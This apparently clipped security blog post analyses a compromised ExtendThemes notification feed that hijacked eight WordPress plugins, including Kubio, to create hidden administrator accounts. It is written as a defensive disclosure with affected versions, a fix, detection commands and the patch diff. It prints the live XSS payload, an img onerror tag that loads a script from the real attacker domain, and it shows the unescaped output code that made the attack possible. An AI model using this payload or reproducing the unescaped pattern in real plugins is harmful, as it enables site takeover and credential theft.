---
title: "Kubio and ExtendThemes Plugins Compromised: Admin Takeover"
source: https://blog.ostorlab.co/kubio-extendthemes-admin-takeover.html
source_host: blog.ostorlab.co
clip_date: 2026-12-09T02:32:24+08:00
trace_id: 24dda5f2-db17-42b9-ade1-5b7bfcb70bc1
content_hash: eb0c4b86587081ff262ab1b192c041ddd3a8b41be523d8c09aca777a8a40720b
status: synced
tags: []
series: null
feed_source: Ostorlab·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 3
  succeeded: 3
  failed_urls: []
notion_page_id: 43075244-d011-81c8-bb9e-d56a79cb4b92
ioc: null
---

[Deep Dive](https://blog.ostorlab.co/category/deep-dive.html)

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/3efdf04507fddc81.png)

## TL;DR

-   A compromised ExtendThemes notification feed pushed JavaScript into WordPress admin pages and created rogue administrator accounts. Wordfence reported the campaign on December 6, 2026.
-   Kubio AI Page Builder and seven sibling plugins are affected, with about 238,000 active installations between them.
-   Wordfence rates the notification cross-site scripting 5.4 Medium, and the observed chain gave the attacker administrator access. No CVE ID is assigned, and no CISA KEV entry exists (catalog 2026.12.04).
-   Install the fixed release for every affected plugin and treat any site that ran the payload as compromised. "How do I fix it?" has the downloads and the feed block.

## Am I affected?

You are affected if all of these hold:

-   One of the eight ExtendThemes plugins is installed and active at an affected version.
-   The site can reach the vendor notification endpoint over the network: kubiobuilder.com over HTTPS, or extendthemes.com over HTTP or HTTPS.
-   The plugin cached the malicious notification, numbered 88002 on the Kubio feed or 88003 on the legacy feed.
-   An administrator opened a wp-admin page while that record was cached.
-   The fixed release is not installed and the feed is not blocked.

Wordfence's test showed the notice on wp-admin pages to every logged-in user, subscribers included. The JavaScript needed an administrator session to create accounts, because every request it makes runs with the permissions of the browser that loads it.

A site that never cached the malicious record did not run the payload. Kubio polls the feed on `admin_init` when the transient is empty, and by a twice-daily scheduled event, so the window depends on when the site last refreshed its cache.

| Plugin | Affected versions | Fixed version | Active installations |
| --- | --- | --- | --- |
| Kubio AI Page Builder | 2.9.5 and earlier | 2.9.5.1 | 80,000+ |
| Colibri Page Builder | 1.0.392 and earlier | 1.0.392.1 | 80,000 |
| Mesmerize Companion | 1.6.179 and earlier | 1.6.179.1 | 50,000 |
| One Page Express Companion | 1.6.55 and earlier | 1.6.55.1 | 10,000 |
| Materialis Companion | 1.3.61 and earlier | 1.3.61.1 | 5,000 |
| SiteLeads | 1.3.0 and earlier | 1.3.0.1 | 10,000 |
| iConvert Email Marketer | 1.2.1 and earlier | 1.2.1.1 | 1,000 |
| iConvert Promoter | 1.3.0 and earlier | 1.3.0.1 | 2,000 |

The installation counts are the WordPress.org figures on December 7, 2026. They add up to about 238,000. Wordfence gives the same split: more than 80,000 for Kubio and roughly 145,000 more for the four legacy plugins.

![Eight plugins with about 238,000 active installations, led by Kubio and Colibri at 80,000 each](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/44cce15421324d13.svg "Figure 1: Active installations of the eight affected plugins. Source: WordPress.org plugin pages, checked December 7, 2026")

Figure 1: Active installations of the eight affected plugins. Source: WordPress.org plugin pages, checked December 7, 2026

Check what is installed with the WordPress command-line tool. The command lists only active plugins, so run it once per site:

```
wp plugin list --status=active --fields=name,version
wp plugin list --status=active | grep -E 'kubio|colibri-page-builder|mesmerize-companion|one-page-express-companion|materialis-companion|siteleads|iconvert-email-marketer|iconvert-promoter'
```

The affected plugins cache the feed in a transient. Kubio uses `kubio_remote_notifications`, and each legacy plugin uses `<template>_notifications`, for example `mesmerize_notifications`:

```
wp transient list | grep -i notifications
wp transient get kubio_remote_notifications
wp db query "SELECT option_name FROM wp_options WHERE option_name LIKE '%_transient_%notifications%'"
```

Adjust `wp_options` if the site uses a custom table prefix.

## How do I fix it?

Install the fixed release of every affected plugin, then delete the cached notifications and block the two feeds until every site is updated. The fixed ZIP files are still served by the WordPress.org download service even though the directory listings are closed.

1.  Download the fixed ZIP for each plugin you run, from the WordPress.org download service:

`text https://downloads.wordpress.org/plugin/kubio.2.9.5.1.zip https://downloads.wordpress.org/plugin/colibri-page-builder.1.0.392.1.zip https://downloads.wordpress.org/plugin/mesmerize-companion.1.6.179.1.zip https://downloads.wordpress.org/plugin/one-page-express-companion.1.6.55.1.zip https://downloads.wordpress.org/plugin/materialis-companion.1.3.61.1.zip https://downloads.wordpress.org/plugin/siteleads.1.3.0.1.zip https://downloads.wordpress.org/plugin/iconvert-email-marketer.1.2.1.1.zip https://downloads.wordpress.org/plugin/iconvert-promoter.1.3.0.1.zip`

1.  Install each ZIP from Plugins > Add New Plugin > Upload Plugin, then choose Replace current with uploaded. On the command line, use the same URL:

`bash wp plugin install https://downloads.wordpress.org/plugin/kubio.2.9.5.1.zip --force --activate`

1.  Confirm the version after the install. The patch release ends in `.1` for every plugin in the table:

`bash wp plugin get kubio --field=version`

1.  Delete the cached notification transients. Kubio's key is `kubio_remote_notifications`; a legacy plugin uses the active theme name plus `_notifications`:

`bash wp transient delete kubio_remote_notifications wp transient delete mesmerize_notifications`

1.  Block both vendor feeds until every affected plugin is updated. Add this as a must-use plugin at `wp-content/mu-plugins/block-extendthemes-feeds.php`. The filter is adapted from Wordfence's recommendation:

`php <?php add_filter( 'pre_http_request', function ( $pre, $args, $url ) { $blocked = array( 'kubiobuilder.com/wp-json/wp/v2/notification', 'extendthemes.com/wp-json/extendthemes/v1/notifications', ); foreach ( $blocked as $needle ) { if ( false !== strpos( $url, $needle ) ) { return new WP_Error( 'blocked_extendthemes_feed', 'Blocked compromised notification feed.' ); } } return $pre; }, 10, 3 );`

1.  If you cannot update or block the feed, deactivate the plugin until you can. A closed listing does not remove an installed plugin, and it keeps fetching the feed.

The fixed builds also bundle a WordPress.org incident notice. It deletes a cached notification that contains the attacker domain, lists suspicious administrator accounts, and reports the fake plugin folder and any matching must-use plugin file. Read its findings before you dismiss it.

## What is the root cause?

Kubio renders the `message` field of a remote notification as HTML without escaping it. A compromised feed can therefore put an event handler into the dashboard of every logged-in user who loads wp-admin. The same missing escape is in the seven sibling plugins.

Kubio's `NotificationsManager` class fetches promotional notices from the vendor's WordPress REST endpoint and caches them for a day. The vulnerable output is in `lib/src/NotificationsManager.php`, version 2.9.5, line 286:

```bash
<?php if ( ! empty( $params['message'] ) ) { ?>
    <div class="kubio-remote-notification-message">
    <?php
        // phpcs:ignore WordPress.Security.EscapeOutput.OutputNotEscaped
        echo wpautop( $params['message'] );
    ?>
        </div>
<?php } ?>
```

`$params` is the `acf` object of one notification from the feed. `wpautop()` converts double line breaks into `<p>` and `<br>` tags. It does not remove HTML that is already in the string, and it does not restrict attributes. The `phpcs:ignore` comment shows the missing output escaping was known when the line was written.

The fetch is just as trusting. The class builds a URL from its base and the site's theme and version, then decodes whatever JSON comes back:

```php
private static $remote_data_url_base = 'https://kubiobuilder.com/wp-json/wp/v2/notification';

$data = wp_remote_get( $url );
$posts = json_decode( wp_remote_retrieve_body( $data ), true );

foreach ( $posts as $post ) {
    $notifications[ $post['id'] ] = $post;
}

set_transient( static::getTransientKey(), $notifications, DAY_IN_SECONDS );
```

There is no signature on the response, no allowlist for the fields, and no HTML filtering before the transient is written. The feed is treated as trusted input.

The legacy plugins share the flaw. Their handler is `theme-data/mesmerize/notifications.php` in version 1.6.179, and it prints the same field:

```ruby
<div class="message">
    <?php echo wpautop( trim( $data['message'] ) ); ?>
</div>
```

Their feed also used plain HTTP in the last affected release. Colibri Page Builder 1.0.305, `src/Notify/NotificationsManager.php`, line 12:

```
private static $remote_data_url_base = "http://extendthemes.com/wp-json/extendthemes/v1/notifications";
```

Plain HTTP means an attacker who can tamper with the network path between the site and the vendor can change the notification in transit. The fixed releases switch that endpoint to HTTPS.

## How is it exploited?

The attacker publishes a notification whose `message` contains an image tag with an `onerror` handler, and the handler runs in an administrator's browser the next time that administrator opens wp-admin.

1.  The attacker gains control of the vendor notification feed and publishes a record. Wordfence saw notification 88002 on `kubiobuilder.com` and notification 88003 on `extendthemes.com`.
2.  The record carries `has_time_boundary` set to false and `after` set to `0`. Kubio's `isTimeToDisplay()` therefore returns true as soon as the record is cached.
3.  Kubio fetches the feed on `admin_init` when the transient is empty, or through the twice-daily scheduled event, and stores the record for one day.
4.  `displayNotification()` prints the message. The broken image is moved off-screen with a style attribute, and its `onerror` handler loads a script from the attacker's server.
5.  The script checks in with the command-and-control server, which can stop the run or skip either of the two chains.
6.  The first chain loads `/wp-admin/user-new.php` and reads the `_wpnonce_create-user` nonce. It creates a visible administrator with a random name and a free-mail address. It then reads the logout link to learn the site's real login URL, including sites that hide `wp-login.php`.
7.  The second chain uploads a fake plugin, "WP Object Cache Extension" 1.1.3 by "CachePress Team", and calls its `cache-rebuild.php`. That file creates a hidden administrator with a service-like name and a backdated registration date, then writes a must-use plugin that hides the account.
8.  The script sends the usernames, passwords and login URL to the command-and-control server.

The message Wordfence published is a single image tag. The `onerror` handler is the first stage, and the rest of the chain runs from the external script:

```
<img src=x onerror="var s=document.createElement('script');s.src='https://kiingxross.com/c-assets/loader.js?v='+Date.now();document.head.appendChild(s)" style="position:absolute;left:-9999px;width:1px;height:1px">
```

Because the image source is the relative path `x`, each page view that displays the notice can also generate a 404 request for `/wp-admin/x` in the access log. That request is a useful lead, but legitimate clients can produce a 404 for the same path, so confirm it with the requests that follow it.

## How does the attack flow?

A poisoned notification is cached by an affected plugin. An administrator loads wp-admin, the unescaped message runs a script, and the script creates visible and hidden administrators and sends their credentials out.

Poisoned notification feed

Plugin caches the record

Admin loads wp-admin

echo wpautop() with no output escaping

Browser runs the onerror script

loader.js creates rogue admins

Fake plugin and hidden admin

Credentials sent to C2

## What can an attacker do?

An attacker who lands the payload in an administrator's session gets the same control over the site that the administrator has. The chain uses that control to create accounts and files that survive the browser closing.

The observed chain can:

-   Create one visible administrator per run. The username is a random six to nine character string and the password is a random 16-character string. The address is at gmail.com, outlook.com, yahoo.com or icloud.com.
-   Create a second, hidden administrator with a service-like name such as `handler` or `support`. Its address is at wordpress.org or example.com or wp-mail.org or site-admin.net. Its registration date is set one to 30 days before the oldest existing user.
-   Install the fake `wp-object-cache-ext` plugin. It is never activated, and its main file does nothing, so an inactive plugin list alone does not explain it.
-   Write a must-use plugin whose name is one of 19 legitimate-looking names plus six hexadecimal characters, encrypted with a per-site key and run through `eval()`.
-   Remove the hidden account from user queries and from the administrator list that Wordfence stores, and lower the user counts on the Users screen.
-   Learn the site's login URL, including a custom login page, and send it with the new credentials to the command-and-control server.

Every step needs the same conditions:

-   An affected plugin is installed and active.
-   The malicious record is in the plugin's transient.
-   An administrator session loads a wp-admin page.
-   The site can reach the attacker's domain.

The account creation runs in the administrator's browser, with the administrator's cookies and IP address, so the server sees ordinary admin requests.

Wordfence did not observe the legacy plugins display the payload in its tests. The legacy feed returned the same message with empty date fields, and the plugins served 01-01-1970 as the end date, which failed their date check. The four legacy plugins still print the message unescaped, and Wordfence confirmed in its lab that a correctly dated notice runs there.

## Why does the fix work?

The patch wraps the message in `wp_kses()` with an allowlist, so the browser never receives an `img` tag or an event handler. This diff is from `lib/src/NotificationsManager.php`, between 2.9.5 and 2.9.5.1:

```bash
<?php if ( ! empty( $params['message'] ) ) { ?>
                <div class="kubio-remote-notification-message">
                <?php
-                   // phpcs:ignore WordPress.Security.EscapeOutput.OutputNotEscaped
-                   echo wpautop( $params['message'] );
+                   echo wp_kses(
+                       wpautop( $params['message'] ),
+                       array(
+                           'p'      => array(),
+                           'br'     => array(),
+                           'strong' => array(),
+                           'b'      => array(),
+                           'em'     => array(),
+                           'i'      => array(),
+                           'span'   => array(),
+                           'a'      => array(
+                               'href'   => true,
+                               'target' => true,
+                               'rel'    => true,
+                           ),
+                       )
+                   );
                ?>
                    </div>
            <?php } ?>
```

`wp_kses()` parses the HTML and keeps only the listed elements and attributes. The list allows paragraphs and line breaks. It also allows text formatting and links. It does not allow `img`, `script`, `style` or any `on*` attribute, so the payload in the message field is removed before the page is built.

The four legacy plugins got the same change in their notification handler, plus `wp_strip_all_tags()` around the `custom_css` value that is printed into a `<style>` block. The fixed ZIPs for all eight plugins contain the message-escaping change.

The fix closes the output path, not the feed. A compromised feed can still send text and links, and it can still change what administrators see. It can no longer run code. The fix also does not remove an account or file that the payload already created, which is why the incident notice scans for the indicators.

## How do I check if I was compromised?

Start with the accounts, the fake plugin folder, the must-use plugin directory and the cached transients. Then read the access log for the request sequence. Wordfence published the indicators, and the fixed builds scan for the same ones.

Administrators, including accounts the backdoor hides from the Users screen:

```
wp user list --role=administrator --fields=ID,user_login,user_email,user_registered
wp db query "SELECT u.ID, u.user_login, u.user_email, u.user_registered FROM wp_users u INNER JOIN wp_usermeta m ON m.user_id = u.ID WHERE m.meta_key LIKE '%capabilities' AND m.meta_value LIKE '%administrator%'"
```

The fake plugin and the must-use plugin:

```bash
ls -la wp-content/plugins/wp-object-cache-ext 2>/dev/null
ls -la wp-content/mu-plugins
grep -Rl "gzinflate" wp-content/mu-plugins 2>/dev/null
```

The stored hidden credentials and the cached payload:

```
wp db query "SELECT option_name, option_value FROM wp_options WHERE option_name LIKE '\_wp\_%\_hd'"
wp transient list | grep -i notifications
grep -Ril "kiingxross" wp-content 2>/dev/null
```

The access log sequence, case-insensitive, with the encoded forms decoded:

```
grep -Ei "GET /wp-admin/x( |\?)" access.log
grep -Ei "user-new\.php|plugin-install\.php\?tab=upload|update\.php\?action=upload-plugin|cache-rebuild\.php" access.log
```

A request to `/wp-admin/x` from an administrator session followed within seconds by the four requests in that list is a strong lead. The same path can return 404 for ordinary reasons, so check the sequence rather than the single line.

If none of these checks finds anything, the site may still have run the payload without leaving a trace. The notice was shown to every logged-in user, but the account creation needed an administrator session. A failed attempt, or one where a subscriber loaded the page, would leave no administrator account behind.

## Timeline

-   2026-12-05 22:59 UTC: the fake plugin package appears to have been built, based on the file timestamps inside the ZIP served by the command-and-control server.
-   2026-12-06 09:13 UTC: first confirmed compromise on the reporter's site, running Kubio 2.9.5.
-   2026-12-06 10:21 UTC: Théophile Bellintani notifies the Wordfence Threat Response Team.
-   2026-12-06 10:47 UTC: Wordfence confirms that both kubiobuilder.com and extendthemes.com are serving the malicious notifications.
-   2026-12-06 11:13 UTC: Wordfence notifies ExtendThemes.
-   2026-12-06 11:41 UTC: Wordfence notifies the WordPress.org Plugins Team.
-   2026-12-06: the Plugins Team closes all eight affected plugins, and the fixed `.1` releases are built between 12:23 and 12:58 UTC.

![The incident went from a built fake plugin on December 5 to eight fixed releases on December 6](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/396a04e1311f42e6.svg "Figure 2: The disclosure and fix timeline. Source: Wordfence and WordPress.org plugin SVN, checked December 7, 2026")

Figure 2: The disclosure and fix timeline. Source: Wordfence and WordPress.org plugin SVN, checked December 7, 2026

## FAQ

### Is there a CVE ID for this incident?

No. Wordfence's advisory says the CVE ID was not yet assigned, and the NVD keyword search for Kubio and ExtendThemes on December 7, 2026 returns no record for the notification feed. The earlier Kubio and ExtendThemes CVEs cover different issues.

### Does updating Kubio remove an administrator the attacker already created?

No. The update stops new notification messages from running code. It does not delete accounts, the fake plugin folder or the must-use plugin. Use the checks in "How do I check if I was compromised?" and remove what you find.

### I run Colibri or Mesmerize, not Kubio. Am I affected?

Yes, if the plugin is at the affected version or an earlier one. The extendthemes.com feed served the same message, and the legacy handler has the same missing escape. Wordfence did not see the payload display there because the record's end date was 01-01-1970, but a correctly dated record would run. Install the `.1` patch release.

### The plugins are closed in the directory. Can I still update?

Yes. The fixed ZIP files are still served by downloads.wordpress.org, and the install steps in "How do I fix it?" use those URLs. The dashboard may not offer the update while the listing is closed, so upload the ZIP or use the command-line install. Confirm the version afterwards.

### Did the attacker change the plugin files on WordPress.org?

No. Delivery was through the notification feed, so the plugin files on the directory were not modified and a file integrity check of the plugin alone would not detect it. The later stages wrote files to the affected site, which is why the checks look at the plugins and must-use plugin directories.

### Was my site attacked if no one saw a notice?

Check the indicators. The notice was shown to every logged-in user, but the account creation needed an administrator session. A failed attempt, or one where only a subscriber loaded the page, may leave no trace.

## References

-   Wordfence, "PSA: Supply Chain Compromise in ExtendThemes Ecosystem via Poisoned Notification Feeds" (checked December 7, 2026): https://www.wordfence.com/blog/2026/12/extendthemes-supply-chain-compromise/
-   Kubio 2.9.5, `lib/src/NotificationsManager.php` (checked December 7, 2026): https://plugins.svn.wordpress.org/kubio/tags/2.9.5/lib/src/NotificationsManager.php
-   Kubio 2.9.5.1, `lib/src/NotificationsManager.php` (checked December 7, 2026): https://plugins.svn.wordpress.org/kubio/tags/2.9.5.1/lib/src/NotificationsManager.php
-   Kubio 2.9.5.1 changelog (checked December 7, 2026): https://plugins.svn.wordpress.org/kubio/tags/2.9.5.1/readme.txt
-   Mesmerize Companion 1.6.179, `theme-data/mesmerize/notifications.php` (checked December 7, 2026): https://plugins.svn.wordpress.org/mesmerize-companion/tags/1.6.179/theme-data/mesmerize/notifications.php
-   Mesmerize Companion 1.6.179.1, `theme-data/mesmerize/notifications.php` (checked December 7, 2026): https://plugins.svn.wordpress.org/mesmerize-companion/tags/1.6.179.1/theme-data/mesmerize/notifications.php
-   Colibri Page Builder 1.0.305, `src/Notify/NotificationsManager.php` (checked December 7, 2026): https://plugins.svn.wordpress.org/colibri-page-builder/tags/1.0.305/src/Notify/NotificationsManager.php
-   Kubio AI Page Builder on WordPress.org (checked December 7, 2026): https://wordpress.org/plugins/kubio/
-   Colibri Page Builder on WordPress.org (checked December 7, 2026): https://wordpress.org/plugins/colibri-page-builder/
-   Mesmerize Companion on WordPress.org (checked December 7, 2026): https://wordpress.org/plugins/mesmerize-companion/
-   One Page Express Companion on WordPress.org (checked December 7, 2026): https://wordpress.org/plugins/one-page-express-companion/
-   Materialis Companion on WordPress.org (checked December 7, 2026): https://wordpress.org/plugins/materialis-companion/
-   SiteLeads on WordPress.org (checked December 7, 2026): https://wordpress.org/plugins/siteleads/
-   iConvert Email Marketer on WordPress.org (checked December 7, 2026): https://wordpress.org/plugins/iconvert-email-marketer/
-   iConvert Promoter on WordPress.org (checked December 7, 2026): https://wordpress.org/plugins/iconvert-promoter/
-   CISA Known Exploited Vulnerabilities catalog, version 2026.12.04 (checked December 7, 2026): https://www.cisa.gov/known-exploited-vulnerabilities-catalog
